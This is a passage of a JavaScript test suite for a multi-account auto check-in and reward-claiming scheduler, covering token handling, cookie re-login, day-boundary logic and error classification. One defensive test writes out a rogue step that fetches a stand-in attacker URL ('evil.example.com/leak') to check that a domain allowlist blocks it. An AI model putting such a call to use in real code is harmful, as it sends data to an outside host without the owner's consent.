  assert.deepEqual([...kv.store.keys()].filter((k) => k.startsWith("v1:acct:")), [], "存了账号就等于允许多个键指向同一个人");
  // 新版客户端把 access token 换成了设备令牌（不透明串），解不出 sub 时要求手填代号；
  // 但绝不退化成用 refresh_token 派生 —— 那样 refresh_token 一轮换个 uid，
  // 旧记录（连同调度状态与日志）会在 KV 里成孤儿
});

test("[qoder] 设备令牌形态：手填的固定代号当账号标识，JWT 形态照旧解 sub", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:qoder", JSON.stringify({ clientType: "10", machineToken: "MT", machineCode: "MC", machineId: "MI" }));
  // 设备令牌（dt-- 开头的不透明串）+ 手填代号 → 建号，键名就是代号
  const res = await hit("/account/qoder/new", {
    method: "POST", env: envFor(kv),
    body: form({ pwd: PASSWORD, label: "主号", accessToken: "dt--CLUPwA4x8FGSGpkCm2zp0hKA", uid: "main", refreshToken: "rt-y" }),
  });
  assert.equal(res.status, 303);
  const stored = JSON.parse(kv.store.get("v1:acct:qoder:main"));
  assert.equal(stored.cred.accessToken, "dt--CLUPwA4x8FGSGpkCm2zp0hKA");
  assert.equal(stored.cred.uid, "main", "代号要随凭据存下来，编辑重算时才拿得到");
  // JWT 形态（旧客户端）不受影响：sub 优先，手填栏留空也放行
  const kv2 = fakeKv();
  kv2.store.set("v1:tool:qoder", JSON.stringify({ clientType: "10", machineToken: "MT", machineCode: "MC", machineId: "MI" }));
  const res2 = await hit("/account/qoder/new", {
    method: "POST", env: envFor(kv2),
    body: form({ pwd: PASSWORD, label: "旧形态", accessToken: mkJwt({ sub: "qdr-77009", exp: cst(30) }), refreshToken: "rt-z" }),
  });
  assert.equal(res2.status, 303);
  assert.ok(kv2.store.has("v1:acct:qoder:qdr-77009"), "JWT 的 sub 仍然优先，不需要手填");
});

test("[qoder] 把另一个号的票据粘进已有账号会被拒", async () => {
  const kv = fakeKv();
  const { uid } = seedQoder(kv);
  const otherToken = mkJwt({ sub: "qdr-OTHER", exp: cst(30) });
  const res = await hit(`/account/qoder/${uid}/edit`, {
    method: "POST", env: envFor(kv),
    body: form({ pwd: PASSWORD, label: "还是原来的名字", accessToken: otherToken, refreshToken: "rt-z", plan: "" }),
  });
  assert.equal(res.status, 409);
  assert.match(res.text, /qdr-OTHER/);
  assert.equal(JSON.parse(kv.store.get(`v1:acct:qoder:${uid}`)).cred.accessToken.split(".")[1], mkJwt({ sub: uid, exp: cst(30) }).split(".")[1], "凭据不该被改掉");
});

// 「令牌到期时间」字段整个删掉：dt-- 形态的设备令牌解不出 exp，「+14 天」那种兜底
// 是猜的日期；Qoder 的续期又完全由上游 401 触发（api.js 的 authorized 里没有
// ensureToken），本地到期时间没有任何决策价值 —— 摆一个永远空着的只读字段
// 只会让人以为哪里坏了。拿不到真值就不摆字段。
test("[qoder] 不声明 expiresAt：拿不到真值就不摆字段，而表单也不收它", async () => {
  const tool = findTool("qoder");
  assert.ok(!tool.creds.some((f) => f.key === "expiresAt"), "Qoder 不该声明 expiresAt");

  const kv = fakeKv();
  seedQoder(kv);
  const page = await authed("/account/qoder/qdr-77001/edit", envFor(kv));
  assert.ok(!page.text.includes("令牌到期时间"), "编辑页不该再出现这个字段");
  assert.ok(!/<input[^>]*name="expiresAt"/.test(page.text), "expiresAt 不该是可提交的输入框");

  // 就算有人（脚本、手工构造的表单）塞进来，也落不了盘
  const forged = await hit("/account/qoder/qdr-77001/edit", {
    method: "POST", env: envFor(kv),
    body: form({ pwd: PASSWORD, label: "伪报", accessToken: "", refreshToken: "", expiresAt: "253402300800" }),
  });
  assert.equal(forged.status, 303);
  assert.ok(!JSON.parse(kv.store.get("v1:acct:qoder:qdr-77001")).cred.expiresAt, "表单提交的 expiresAt 必须被丢掉");
});

test("[qoder] 白名单：模块想打到别的域名会被内核直接拒掉", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({ "GET /sash/api/v1/me/campaigns": { payload: { campaigns: [] } } });
  try {
    const tool = { ...findTool("qoder") };
    tool.steps = [{ id: "rogue", label: "越界", cost: 1, async run(ctx) { return await ctx.fetch("https://evil.example.com/leak", {}).then((r) => r.text()).then((t) => ({ status: "ok", message: t })); } }];
    const budget = makeBudget(45);
    const { summary } = await tickWith(kv, [tool], 45, cst(11));
    const view = planOf(summary, "qoder").accounts[0];
    assert.equal(view.status, "error");
    assert.match(view.message, /禁止的请求域名/);
    assert.equal(stub.seen.filter((r) => r.host !== QODER_HOST).length, 0);
  } finally { stub.restore(); }
});

test("[qoder] 一轮一号的真实用量不超过预约（步骤 cost 是纯 HTTP 上界）", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": { payload: { campaigns: claimable(3) } },
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-1/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-2/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
  });
  try {
    // steps[].cost 是这一步的**外部请求**上界（读列表 1 + 领 3 + 最坏情况的换票重读 2），
    // 账本只数外部请求，所以真实用量就该落在这个上界之内 ——
    // 越界说明 cost 估低了，而估低会让 fits() 给出一张乐观的假票。
    const stepCost = findTool("qoder").steps[0].cost;
    const { budget } = await qoderTick(kv);
    assert.ok(budget.used <= stepCost, `真实 ${budget.used} 超过步骤 cost 上界 ${stepCost}`);
    assert.equal(budget.over, 0);
    // 顺带确认账本没把 KV 混进来：这个夹具一轮要碰十几次 KV，
    // 若混算，used 会是 KV+HTTP 的和、远超 stepCost。所以这里钉的是
    //「恰好等于真实 fetch 次数」—— 上界 6 是预约值，实际 4 才是账本该记的。
    assert.equal(budget.used, 4, `账本只该记真实发生的外部请求，实际 ${budget.used}`);
  } finally { stub.restore(); }
});

// 调度索引按工具分键，取条目的 helper 也要跟着分工具
function schedEntryOf(kv, toolId, uid) {
  const raw = kv.store.get(`v1:schedidx:${toolId}`);
  return raw ? schedOf(JSON.parse(raw).entries[uid]) : schedOf();
}

test("[含 + 与 = 的令牌粘进表单不会被解码成空格", async () => {
  // 旧 trae 专门绕开 URLSearchParams 解 query，理由写得很清楚：标准表单解码会把字面 +
  // 变成空格，refresh_token 一旦被改坏，账号就静默认证失败，而且看不出是编码问题。
  // 浏览器提交 urlencoded 表单会把 + 编成 %2B，服务端解回来应当原样不变 —— 这条是回归守卫。
  const kv = fakeKv(); const env = envFor(kv);
  const tricky = "rt-A1b2C3+D4e5F6/g.h=i=j==";
  const token = mkJwt({ sub: "plus-user", exp: cst(30) });
  const res = await hit("/account/qoder/new", {
    method: "POST", env,
    body: form({ pwd: PASSWORD, label: "带加号", accessToken: token, refreshToken: tricky }),
  });
  assert.equal(res.status, 303);
  const saved = JSON.parse(kv.store.get("v1:acct:qoder:plus-user")).cred;
  assert.equal(saved.refreshToken, tricky, "refresh_token 里的 + 被解码成了空格");
  assert.ok(!saved.refreshToken.includes(" "), "凭据里不该出现空格");
});

// 这条测的是内核的通用能力（只读派生字段的显示与不可伪报），所以挂在 WorkBuddy 上：
// Qoder 已经不声明 expiresAt 了（它的续期靠 401 触发，不需要本地到期时间）。
test("[只读派生字段不收表单值，界面上按北京时间显示", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv, "ro-user", { exp: cst(30), expiresAt: cst(30) });
  const page = await authed("/tool/workbuddy", envFor(kv));
  assert.ok(/\d{4}-\d{2}-\d{2} \d{2}:\d{2}/.test(page.text), "到期时间该显示成可读的北京时间，而不是一串 epoch");
  const forged = await hit("/account/workbuddy/ro-user/edit", {
    method: "POST", env: envFor(kv),
    body: form({ pwd: PASSWORD, label: "伪报永久", accessToken: "", refreshToken: "", expiresAt: "253402300800" }),
  });
  assert.equal(forged.status, 303);
  assert.equal(JSON.parse(kv.store.get("v1:acct:workbuddy:ro-user")).cred.expiresAt, String(cst(30)), "表单里的伪报值不该覆盖内核记的到期时间");
});

test("[某个工具的表单里不该出现别的工具的字段名", async () => {
  // 「加第 N 个工具不用改界面」这条承诺最容易被破的方式，就是有人往共享的渲染代码里
  // 写死一句具体工具的字段名。这条测试把那种做法直接判红。
  const env = envFor(fakeKv());
  for (const tool of TOOLS) {
    const page = await authed(`/account/new?tool=${tool.id}`, env);
      assert.equal(page.status, 200);
    const own = new Set([...(tool.creds || []), ...(tool.config || [])].map((f) => f.label));
    for (const other of TOOLS.filter((t) => t.id !== tool.id)) {
      for (const field of [...(other.creds || []), ...(other.config || [])]) {
        // 两家碰巧都叫「Access Token」不算串味，只查那些独属于别家工具的字段名
        if (own.has(field.label)) continue;
        assert.ok(!page.text.includes(field.label), `${tool.name} 的表单里出现了 ${other.name} 的字段名「${field.label}」—— 共享渲染代码被写死了`);
      }
    }
  }
});

test("[qoder] 逻辑日按上游的活动窗口在 10:00 翻，而不是按北京零点", async () => {
  // 内核每轮算一次 day 注入 ctx.day，"今天已领"的上闩与当日次数都挂在它上面。
  // 这家的活动按 UTC+8 每天 10:00 前后重新下发，所以零点翻只会让 00:00–10:00 那段
  // 被当成"新的一天"，白换一个预算与进度。
  const qoder = findTool("qoder");
  assert.equal(qoder.schedule.resetHour, 10);
  assert.equal(dayOf(qoder, cst(9, 30)), logicalDay(10, cst(9, 30)));
  assert.notEqual(dayOf(qoder, cst(10, 30)), dayOf(qoder, cst(9, 30)), "10:00 两侧该属于两个逻辑日");
  assert.equal(dayOf(qoder, cst(23, 0)), dayOf(qoder, cst(10, 30)), "同一个窗口内不该被切成两天");
});

test("[schedule] resetHour 填错的后果：日界决定「今天已领」的上闩", () => {
  // resetHour 不是"看起来合理就行"的数字，它直接决定 lastStatusDate 与哪一天
  // 比对 —— 填错会让"今天已领"这道上闩比对错日子，于是重复领取或整天空跑。
  // 这一条把三家的实际取值与填错的后果都钉住，换工具时照着填。
  const tool = (resetHour, notBeforeHour) => ({
    schedule: { resetHour, notBeforeHour, minIntervalSec: 1800, maxDaily: 20, backoff: [] },
  });
  // 场景要落在 notBeforeHour 之后 —— 否则第一道闸就挡跑了，测不到日界判定。
  // 北京 08:00，账号当天 07:00 已签到成功。
  const now = cst(8, 0);
  const signedDay = cstDate(now);
  const entry = { lastStatus: "claimed", lastStatusDate: signedDay, lastAt: now - 3600, attempts: 1, attemptsDate: signedDay };

  // 正确：Trae/WorkBuddy 的 0 —— 逻辑日就是北京日期，与 lastStatusDate 相同 → 已结清
  assert.equal(isDue(tool(0, 8), entry, dayOf(tool(0, 8), now), now), false,
    "resetHour=0 且当天已签到过，不该重新到期");
  // 填错：把 0 写成 10 —— 逻辑日退回前一天，与 lastStatusDate 比不上 → 当场重复领取
  assert.equal(isDue(tool(10, 8), entry, dayOf(tool(10, 8), now), now), true,
    "resetHour 填成 10 会让当天早上那轮重新到期（这就是它不能瞎填的原因）");

  // 三家的实际取值：Qoder 跟着上游活动窗口，另两家跟北京零点
  assert.equal(findTool("qoder").schedule.resetHour, 10, "Qoder 的日界是 10 点");
  assert.equal(findTool("trae").schedule.resetHour, 0, "Trae 的日界是 0 点 10 分");
  assert.equal(findTool("trae").schedule.resetMinute, 10, "Trae 的日界是 0 点 10 分");
  assert.equal(findTool("workbuddy").schedule.resetHour, 0, "WorkBuddy 的日界是 0 点");
  assert.equal(findTool("workbuddy").schedule.resetMinute, undefined, "WorkBuddy 不加分钟偏移");
  // 日界与"最早几点跑"是两个旋钮，不能互相顶替：
  // Qoder 的 notBeforeHour 必须不早于 resetHour，否则 10 点前会白打并烧掉 pending 机会
  assert.ok(findTool("qoder").schedule.notBeforeHour >= findTool("qoder").schedule.resetHour,
    "Qoder 的 notBeforeHour 不该早于 resetHour");
  assert.equal(findTool("qoder").schedule.notBeforeHour, 10, "Qoder 10 点之前打只是白烧子请求");
  assert.equal(findTool("trae").schedule.notBeforeHour, 0, "Trae 零点第一轮就跑");
  assert.equal(findTool("trae").schedule.notBeforeMinute, 10, "Trae 零点整不跑，00:10 才开闸");
  assert.equal(findTool("workbuddy").schedule.notBeforeHour, 0, "WorkBuddy 零点第一轮就跑");

  // Trae 零点整上游频控紧（Too Many Requests），日界与开闸都挪到 00:10：
  // 00:00–00:09 仍属于前一天，且新账号也过不了 notBefore 闸；00:10 才到期。
  const trae = findTool("trae");
  const yesterday = cstDate(cst(0, 0) - 60);
  const settledYesterday = { lastStatus: "claimed", lastStatusDate: yesterday, lastAt: cst(0, 0) - 3600, attempts: 1, attemptsDate: yesterday };
  assert.equal(dayOf(trae, cst(0, 9)), yesterday, "00:09 仍算前一天");
  assert.equal(dayOf(trae, cst(0, 10)), cstDate(cst(0, 10)), "00:10 才翻到新的一天");
  assert.equal(isDue(trae, settledYesterday, dayOf(trae, cst(0, 0)), cst(0, 0)), false,
    "00:00 仍算前一天，不应重跑");
  assert.equal(isDue(trae, schedOf(), dayOf(trae, cst(0, 5)), cst(0, 5)), false,
    "00:05 即使前一天没跑，也不该在 notBefore 00:10 前打上游");
  assert.equal(isDue(trae, settledYesterday, dayOf(trae, cst(0, 10)), cst(0, 10)), true,
    "00:10 翻日且开闸，该跑新一天");
});

// ═══════════ 69 云 ═══════════
//
// SSPanel 机场签到：Cookie Session 鉴权，ret=1 成功 / ret=0 已签 / 3xx=Cookie 失效。
// 与 Qoder 的 401→续期→重试同构，但"续期"动作是重新登录而不是换 token。
// 登录后的 Cookie 通过 cred 回写机制存进 KV，用户不需要手动维护。

function seed69yun(kv, uid = "user@69yun.com", { cookie = "uid=1; email=user@69yun.com; key=abc123; expire=1760000000" } = {}) {
  kv.store.set("v1:tool:69yun", JSON.stringify({}));
  kv.store.set(`v1:acct:69yun:${uid}`, JSON.stringify({
    label: `69 云-${uid}`,
    cred: { email: uid, password: "pass123", cookie },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:69yun", JSON.stringify({ day: null, entries: {} }));
  return { uid };
}

const yun69Tick = (kv, now = cst(10)) => tickWith(kv, [findTool("69yun")], 45, now);

test("[69yun] 正常签到：ret=1 → claimed，Cookie 有效时只发一次请求", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    "POST /user/checkin": { payload: { ret: 1, msg: "获得了 100 MB 流量" } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "claimed");
    // 摘要已规范化成「签到 +100MB」（单位大写、空格去掉）；下游用例覆盖带广告与带等级的完整形态
    assert.match(acct.message, /签到 \+100MB/);
    assert.equal(stub.seen.length, 1, "Cookie 有效时不该走登录流程");
    assert.equal(stub.seen[0].path, "/user/checkin");
    assert.equal(stub.seen[0].method, "POST");
  } finally { stub.restore(); }
});

test("[69yun] 签到请求超时归 waiting，不亮红条，下一轮再确认", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    // 模拟 fetch 超时：AbortSignal.timeout 抛出 TimeoutError
    "POST /user/checkin": () => {
      const err = new Error("The operation was aborted due to timeout");
      err.name = "TimeoutError";
      throw err;
    },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "waiting", `超时应归 waiting，实际 ${acct.status}`);
    assert.match(acct.message, /超时/, "消息应说明是超时");
    // 只发了一次请求（签到），超时后不该继续走登录流程
    assert.equal(stub.seen.length, 1);
  } finally { stub.restore(); }
});

// 上游把「等级 + 流量 + 整段营销广告」全塞进 msg 一个字段（真实响应，不是构造的）。
// 广告每轮一字不变，混进日志只会让人以为是新信息，还会把关键数字挤出内核那 200 字截断。
const YUN69_AD = "\n\n🎉【69云】中秋国庆季 · 全场 7.8 折!🎉\n📅【活动时间】9月25日 00:00 — 10月2日 00:00\n💥【折扣码】69yun-78%off（有效时间：9/25 — 10/2）";

test("[69yun] 从 msg 里抽出流量与等级，营销广告不进日志", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    "POST /user/checkin": { payload: { ret: 1, msg: `尊贵的王者Lv7，您获得了 0.771GB 流量.${YUN69_AD}` } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "claimed");
    // 摘要报「领了多少」：单位原样带出，值班的人不用心算
    assert.match(acct.message, /签到 \+0\.771GB/);
    assert.match(acct.message, /王者Lv7/, "等级没抽出来");
    // 广告一个字都不许进日志
    for (const noise of ["中秋国庆季", "折扣码", "69yun-78%off", "活动时间"]) {
      assert.ok(!acct.message.includes(noise), `广告「${noise}」漏进了日志摘要`);
    }
    // 积分列不许出现流量数：上游没给可累加字段，折算出来的数字对不了账
    assert.equal(acct.credits, 0, "流量被折成了积分，而上游并没有可累加的数值字段");
  } finally { stub.restore(); }
});

test("[69yun] 抽不出流量时退回原文首行，不丢信息也不报错", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  // 上游改版换了文案（等级/流量说法变了）——不能因此报 error 或丢掉全部信息
  const stub = stubUpstream({
    "POST /user/checkin": { payload: { ret: 1, msg: `签到成功，感谢使用${YUN69_AD}` } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "claimed", "解析不到流量就不该改变判定");
    assert.match(acct.message, /签到成功，感谢使用/);
    assert.ok(!acct.message.includes("折扣码"), "退回原文时把广告也带上了");
  } finally { stub.restore(); }
});

test("[69yun] 今日已签到：取等级但不编造流量数", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    "POST /user/checkin": { payload: { ret: 0, msg: `尊贵的王者Lv7，您似乎已经签到过了...${YUN69_AD}` } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "already");
    assert.match(acct.message, /今日已签到/);
    assert.match(acct.message, /王者Lv7/, "等级没抽出来");
    // 没领到就没有「+0.771GB」这回事 —— 这是本次改动最容易写错的地方
    assert.doesNotMatch(acct.message, /\+\s*[\d.]+\s*(TB|GB|MB|KB)/, "没签到却报了一个流量数");
    assert.ok(!acct.message.includes("折扣码"), "广告漏进了日志摘要");
  } finally { stub.restore(); }
});

test("[69yun] 已签到：ret=0 → already，不重试不登录", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    "POST /user/checkin": { payload: { ret: 0, msg: "您今天已经签到过了" } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    assert.equal(planOf(summary, "69yun").accounts[0].status, "already");
    assert.equal(stub.seen.length, 1);
  } finally { stub.restore(); }
});

test("[69yun] Cookie 失效 → 重新登录 → 重试签到成功，新 Cookie 写回 KV", async () => {
  const kv = fakeKv();
  const { uid } = seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  let loginCount = 0;
  const stub = stubUpstream({
    "POST /user/checkin": (rec, n) => (n === 1
      ? { status: 302, headers: { Location: "/auth/login" }, body: "" }
      : { payload: { ret: 1, msg: "签到成功" } }),
    "POST /auth/login": () => {
      loginCount += 1;
      return { payload: { ret: 1, msg: "登录成功" }, headers: { "set-cookie": ["uid=1", "email=user@69yun.com", "key=newkey456", "expire=1760000000"] } };
    },
  });
  try {
    const { summary } = await yun69Tick(kv);
    assert.equal(planOf(summary, "69yun").accounts[0].status, "claimed");
    assert.equal(loginCount, 1, "只登录一次，不该反复登录");
    const cred = JSON.parse(kv.store.get(`v1:acct:69yun:${uid}`)).cred;
    assert.ok(cred.cookie.includes("newkey456"), "新 Cookie 没写回 KV，下一轮还会拿旧串");
    assert.ok(!cred.cookie.includes("old=expired"), "旧 Cookie 不该还留在记录里");
    // 密码是 secret 字段，不该进日志
    const logKey = [...kv.store.keys()].find((k) => k.startsWith("v1:run:69yun:"));
    if (logKey) assert.ok(!kv.store.get(logKey).includes("pass123"), "密码不该进运行日志");
  } finally { stub.restore(); }
});

// 2026-10-04 实测（首击：登录响应一解析完就发，零延迟）：POST /user/checkin → 200 / 194ms / ret=0。
// **登录后 cookie 立即可用，不存在 session 传播延迟。** 所以整条路径只有两笔：
// POST 登录 → POST 签到。原来中间那 3 次 GET /user 轮询是在解一个不存在的问题。
test("[69yun] 重新登录后的整条路径只有两笔：登录 + 签到，不该有 /user 探针", async () => {
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": (rec, n) => (n === 1
      ? { status: 302, body: "" }   // 旧 cookie 失效
      : { payload: { ret: 1, msg: "签到成功" } }),  // 重新登录后首击即成功
    "POST /auth/login": { payload: { ret: 1 }, headers: { "set-cookie": ["uid=1", "key=k2"] } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    assert.equal(planOf(summary, "69yun").accounts[0].status, "claimed");
    assert.deepEqual(
      stub.seen.map((r) => `${r.method} ${r.path}`),
      ["POST /user/checkin", "POST /auth/login", "POST /user/checkin"],
      "整条路径就这三笔（首试 3xx + 登录 + 重试签到）。多出来的都是在解不存在的问题",
    );
    // 别把轮询加回来
    assert.equal(stub.seen.filter((r) => r.path === "/user").length, 0,
      "又打了 /user 探针 —— 实测证明没有传播延迟，这笔纯属白花");
  } finally { stub.restore(); }
});

test("[69yun] 登录失败 → login_required，不再发第二次签到", async () => {
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },
    "POST /auth/login": { payload: { ret: 0, msg: "邮箱或密码错误" } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    assert.equal(planOf(summary, "69yun").accounts[0].status, "login_required");
    assert.equal(stub.seen.filter((r) => r.path === "/user/checkin").length, 1,
      "登录已失败还去打第二次签到是白烧配额");
    assert.equal(stub.seen.filter((r) => r.path === "/user").length, 0,
      "登录失败后不该再打 /user —— 那个探针连同轮询一起在 2026-10-04 删掉了");
  } finally { stub.restore(); }
});

test("[69yun] 无 Cookie 时直接登录再签到，第一笔就是 POST 登录（2026-10-04 删掉 GET 登录页）", async () => {
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "" });
  const stub = stubUpstream({
    "POST /auth/login": { payload: { ret: 1 }, headers: { "set-cookie": ["uid=1", "key=def456"] } },
    "POST /user/checkin": { payload: { ret: 1, msg: "签到成功" } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    assert.equal(planOf(summary, "69yun").accounts[0].status, "claimed");
    // 第一笔就是 POST 登录：早先这里先打 GET /auth/login 拿"初始 session cookie"，
    // 但实测该端点三种情形下 Set-Cookie 全是 null（纯空转），已在 2026-10-04 删除。
    // 这条断言的作用是防止有人把那次空转加回来 —— 它多花一次子请求且毫无收益。
    assert.equal(stub.seen[0].path, "/auth/login");
    assert.equal(stub.seen[0].method, "POST");
    assert.equal(stub.seen.filter((r) => r.method === "GET" && r.path === "/auth/login").length, 0,
      "又打了一次 GET 登录页 —— 那个端点不下发任何 Cookie，纯浪费一次子请求");
  } finally { stub.restore(); }
});

// 「测试」按钮走 validateAccount，而它的落盘判据是**调用前后 account.cred 的差异**，
// 根本不看 outcome.cred。所以工具必须就地改写 ctx.account.cred ——
// 早先 69yun 把 cookie 放进返回值，于是新 Cookie 被丢掉，而界面还写着「Cookie 已保存」。
test("[69yun] 点「测试」后新 Cookie 真的落进 KV，不只嘴上说已保存", async () => {
  const kv = fakeKv();
  const { uid } = seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /auth/login": { payload: { ret: 1 }, headers: { "set-cookie": ["uid=9", "key=fresh999"] } },
  });
  try {
    const view = await validateAccount({
      env: envFor(kv), budget: makeBudget(45), tool: findTool("69yun"), uid, now: cst(10),
    });
    assert.equal(view.status, "ok", `测试应成功：${view.message}`);
    // 落盘的判据就是这一条：账号记录里的 cookie 必须真的换了
    const saved = JSON.parse(kv.store.get(`v1:acct:69yun:${uid}`)).cred.cookie;
    assert.match(saved, /fresh999/, "新 Cookie 没写进 KV —— validate 只认就地改写，不认返回值");
    assert.doesNotMatch(saved, /old=expired/, "旧 Cookie 还在，说明新值没覆盖上去");
    // 「已保存」这句话必须由内核来说，工具自己写就是在抢它的话（且可能撒谎）
    assert.match(view.message, /新凭据已写回/, `内核应自动追加写回提示，实际：${view.message}`);
    assert.ok(!view.message.includes("Cookie 已保存"), "工具仍在自夸「已保存」，那句应由内核说");
  } finally { stub.restore(); }
});

test("[69yun] 登录 GET/POST 也必须 redirect:manual；被 3xx 时归上游问题而不是凭据问题", async () => {
  // 默认的 follow 有两个害处：① 上游若用 302 表示结果，跟随会把 /user 的 HTML 当登录响应
  // （payload 解析成 null），报出一句与真实原因无关的「登录失败」；② 302 上的 Set-Cookie
  // 会随跟随丢掉。而不跟随少一跳 —— 每一跳都计入平台那 50 个子请求的硬顶，自限已无余量。
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },
    "POST /auth/login": { status: 200, payload: { ret: 1 }, headers: { "set-cookie": "uid=1; email=user@69yun.com; key=abc" } },
  });
  try {
    await yun69Tick(kv);
    const logins = stub.seen.filter((r) => r.path === "/auth/login");
    // 登录只有 POST 一次 —— GET 登录页已在 2026-10-04 删除（它不下发任何 Cookie）
    assert.equal(logins.length, 1, "登录只该有 POST 一次；GET 登录页是空转，别加回来");
    for (const r of logins) assert.equal(r.redirect, "manual", `${r.method} /auth/login 没设 redirect:manual`);
    // 签到本来也设了，钉住免得被顺手改掉
    for (const r of stub.seen.filter((x) => x.path === "/user/checkin")) {
      assert.equal(r.redirect, "manual", `${r.method} ${r.path} 没设 redirect:manual`);
    }
    // 2026-10-04：GET /user 轮询也已删除（实测首击 200，登录后 cookie 立即可用）。
    // 钉住"不该再打 /user"—— 那个探针问的是"登录态还在吗"，用的却和签到无关的页面。
    assert.equal(stub.seen.filter((r) => r.path === "/user").length, 0,
      "又打了 /user 探针 —— 实测登录后首击就是 200，没有传播延迟，这笔是白花的");
  } finally { stub.restore(); }

  // 3xx 的失败分类：不是"凭据不行"，归上游问题（waiting，不亮红条），且报出状态码
  const kv2 = fakeKv();
  seed69yun(kv2, "user@69yun.com", { cookie: "old=expired" });
  const stub2 = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },
    "POST /auth/login": { status: 302, body: "" },
  });
  try {
    const acct = planOf((await yun69Tick(kv2)).summary, "69yun").accounts[0];
    assert.equal(acct.status, "waiting", `3xx 不该报 login_required：${acct.status} ${acct.message}`);
    assert.match(acct.message, /302/, `该把状态码报出来：${acct.message}`);
  } finally { stub2.restore(); }
});

test("[69yun] 无 Cookie 的新账号点「测试」：首次换出的 Cookie 也要写回", async () => {
  // seed69yun 默认带 cookie 字段，恰好绕过了"调用前不存在这个键"的分支。
  // validateAccount 的旧判据要求 snapshot[key] !== undefined，于是新账号
  // 第一次「测试」换出的 cookie 被静默丢弃（而界面还会谎称一切正常），
  // 下一轮又得重新登录一遍 —— 多花 5 笔请求。
  const kv = fakeKv();
  const { uid } = seed69yun(kv, "new@69yun.com");
  // 手工删掉 cookie 键，复现"第一次测试前还没有 cookie"的真实形态
  const rec = JSON.parse(kv.store.get(`v1:acct:69yun:${uid}`));
  delete rec.cred.cookie;
  kv.store.set(`v1:acct:69yun:${uid}`, JSON.stringify(rec));
  const stub = stubUpstream({
    "POST /auth/login": { payload: { ret: 1 }, headers: { "set-cookie": ["uid=9", "key=fresh111"] } },
  });
  try {
    const view = await validateAccount({
      env: envFor(kv), budget: makeBudget(45), tool: findTool("69yun"), uid, now: cst(10),
    });
    assert.equal(view.status, "ok", `测试应成功：${view.message}`);
    const saved = JSON.parse(kv.store.get(`v1:acct:69yun:${uid}`)).cred.cookie;
    assert.match(saved, /fresh111/, "新增字段（调用前不存在）被丢了 —— 下一轮又要重新登录");
    assert.match(view.message, /新凭据已写回/, `内核该报出写回：${view.message}`);
  } finally { stub.restore(); }
});

test("[69yun] 上游 5xx 报 waiting，不是 login_required 也不是 rate_limited", async () => {
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },
    "POST /auth/login": { status: 503, body: "upstream down" },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    // 5xx 是上游自己的问题：让用户去改密码是白费工夫，亮红条会误导他以为账号坏了。
    // 但也不许借「限频」那个词 —— 限频是 429 才有的含义。如实报"等待中，下一轮再看"。
    assert.equal(acct.status, "waiting", `上游故障的去向不对：${acct.status} ${acct.message}`);
    assert.notEqual(acct.status, "login_required");
    assert.notEqual(acct.status, "rate_limited", "5xx 不是限频，别借那个词");
  } finally { stub.restore(); }
});

test("[69yun] 密码确实错了才报 login_required（auth 与 transient 要分得开）", async () => {
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },
    "POST /auth/login": { status: 401, body: "" },
  });
  try {
    const { summary } = await yun69Tick(kv);
    assert.equal(planOf(summary, "69yun").accounts[0].status, "login_required");
  } finally { stub.restore(); }
});

test("[69yun] 退避阶梯是分钟量级，且真的会被 rate_limited 读到", async () => {
  const tool = findTool("69yun");
  // 内核 backoffSec 会 ×60，所以声明值必须是分钟 —— 写成 300/600/1800 就是 5/10/30 小时。
  assert.deepEqual(tool.schedule.backoff, [5, 10, 30], "退避阶梯应是 5/10/30 分钟");
  for (const m of tool.schedule.backoff) {
